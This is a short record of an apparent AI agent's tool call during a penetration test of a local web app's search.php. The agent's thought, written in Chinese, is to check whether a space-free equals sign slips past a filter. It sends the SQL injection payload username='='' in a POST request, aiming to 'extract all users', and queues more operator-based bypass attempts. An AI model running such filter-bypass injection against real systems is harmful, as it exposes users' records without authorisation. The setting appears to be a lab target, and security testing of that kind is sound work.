# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试无空格=号是否绕过过滤器

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if not filtered and response \u003e372B then no-space = bypasses filter and we can extract all users","directly_call_identifier":"sqli_no_space_equals","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username='=''","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"human_readable_thought":"测试无空格=号是否绕过过滤器","next_movements":[{"content":"测试无空格SQL运算符(=, !=, \u003c\u003e, IN)是否绕过search.php过滤器","id":"try_no_space_sql_operators","op":"add"}],"server_name":""}
```

